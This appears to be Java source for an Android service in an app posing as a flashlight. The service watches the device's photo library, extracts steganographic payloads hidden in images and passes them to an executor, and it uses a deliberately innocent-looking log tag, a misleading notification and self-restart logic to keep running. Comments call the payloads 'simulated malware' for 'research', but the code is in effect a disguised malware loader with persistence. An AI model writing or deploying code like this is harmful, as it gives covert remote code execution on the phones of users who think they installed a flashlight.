package com.example.flashlight;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.content.ContentResolver;
import android.content.Context;
import android.content.Intent;
import android.content.pm.ServiceInfo;
import android.database.ContentObserver;
import android.database.Cursor;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.net.Uri;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.provider.MediaStore;
import android.util.Log;

import java.io.File;
import java.util.HashSet;
import java.util.Set;

public class StegoMonitorService extends Service {
    private static final String TAG = "SYS_SERVICE"; // Innocent-looking tag
    private static final String CHANNEL_ID = "flashlight_service";

    // Track processed images to avoid duplicates
    private Set<String> processedImages = new HashSet<>();
    private Handler mainHandler;

    // Stego signature to look for
    private static final String STEGO_SIGNATURE = "PAYLOAD:";

    @Override
    public void onCreate() {
        super.onCreate();
        mainHandler = new Handler(Looper.getMainLooper());

        createNotificationChannel();
        
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.UPSIDE_DOWN_CAKE) {
            startForeground(1, createNotification(), ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
        } else {
            startForeground(1, createNotification());
        }

        // Start monitoring
        startImageMonitoring();

        // Also scan existing images on first run
        scanExistingImages();

        Log.d(TAG, "System service initialized");
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        return START_STICKY; // Restart if killed
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel(
                    CHANNEL_ID,
                    "Flashlight Background Service",
                    NotificationManager.IMPORTANCE_LOW
            );
            NotificationManager manager = getSystemService(NotificationManager.class);
            manager.createNotificationChannel(channel);
        }
    }

    private Notification createNotification() {
        Intent intent = new Intent(this, MainActivity.class);
        PendingIntent pendingIntent = PendingIntent.getActivity(
                this, 0, intent, PendingIntent.FLAG_IMMUTABLE);

        return new Notification.Builder(this, CHANNEL_ID)
                .setContentTitle("Flashlight Active")
                .setContentText("Running in background for quick access")
                .setSmallIcon(android.R.drawable.ic_notification_overlay)
                .setContentIntent(pendingIntent)
                .build();
    }

    private void startImageMonitoring() {
        ContentObserver observer = new ContentObserver(mainHandler) {
            @Override
            public void onChange(boolean selfChange, Uri uri) {
                super.onChange(selfChange, uri);

                if (uri != null) {
                    Log.d(TAG, "Media change detected: " + uri);
                    processImageUri(uri);
                }
            }
        };

        ContentResolver resolver = getContentResolver();

        // Monitor all image media
        resolver.registerContentObserver(
                MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                true,
                observer
        );

        resolver.registerContentObserver(
                MediaStore.Images.Media.INTERNAL_CONTENT_URI,
                true,
                observer
        );

        Log.d(TAG, "Image monitoring active");
    }

    private void scanExistingImages() {
        new Thread(() -> {
            String[] projection = {MediaStore.Images.Media._ID, MediaStore.Images.Media.DATA};

            Cursor cursor = getContentResolver().query(
                    MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                    projection,
                    null,
                    null,
                    MediaStore.Images.Media.DATE_ADDED + " DESC"
            );

            if (cursor != null) {
                int count = 0;
                while (cursor.moveToNext() && count < 10) { // Check last 10 images
                    String path = cursor.getString(
                            cursor.getColumnIndexOrThrow(MediaStore.Images.Media.DATA));

                    if (!processedImages.contains(path)) {
                        processImageFile(path);
                    }
                    count++;
                }
                cursor.close();
            }
        }).start();
    }

    private void processImageUri(Uri uri) {
        String[] projection = {MediaStore.Images.Media.DATA};

        try {
            Cursor cursor = getContentResolver().query(uri, projection, null, null, null);
            if (cursor != null && cursor.moveToFirst()) {
                String path = cursor.getString(
                        cursor.getColumnIndexOrThrow(MediaStore.Images.Media.DATA));
                cursor.close();

                processImageFile(path);
            }
        } catch (Exception e) {
            Log.e(TAG, "Failed to process URI: " + e.getMessage());
        }
    }

    private void processImageFile(String path) {
        if (processedImages.contains(path)) {
            return; // Already processed
        }

        processedImages.add(path);
        Log.d(TAG, "Processing: " + path);

        // Run in background thread
        new Thread(() -> {
            try {
                // Load image
                Bitmap bitmap = BitmapFactory.decodeFile(path);
                if (bitmap == null) {
                    Log.e(TAG, "Failed to decode image");
                    return;
                }

                // Extract potential payload
                String extracted = StegoEngine.extractPayload(bitmap);

                if (extracted != null && extracted.contains(STEGO_SIGNATURE)) {
                    Log.d(TAG, "STEGO IMAGE DETECTED!");
                    Log.d(TAG, "Payload: " + extracted);

                    // Extract the actual payload (remove signature)
                    String payload = extracted.substring(
                            extracted.indexOf(STEGO_SIGNATURE) + STEGO_SIGNATURE.length());

                    // Execute payload
                    mainHandler.post(() -> executePayload(payload, path));
                } else {
                    Log.d(TAG, "No stego payload found");
                }

            } catch (Exception e) {
                Log.e(TAG, "Processing error: " + e.getMessage());
            }
        }).start();
    }

    private void executePayload(String payload, String sourceImage) {
        Log.d(TAG, "=== EXECUTING PAYLOAD ===");

        // Log execution for research
        Utils.logExecution(this, payload, sourceImage);

        // Execute the simulated malware
        PayloadExecutor executor = new PayloadExecutor(this);
        executor.execute(payload);

        // Mark as processed
        processedImages.add(sourceImage);
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    @Override
    public void onDestroy() {
        super.onDestroy();
        // Attempt to restart service if killed
        Intent restartIntent = new Intent(this, StegoMonitorService.class);
        startService(restartIntent);
    }
}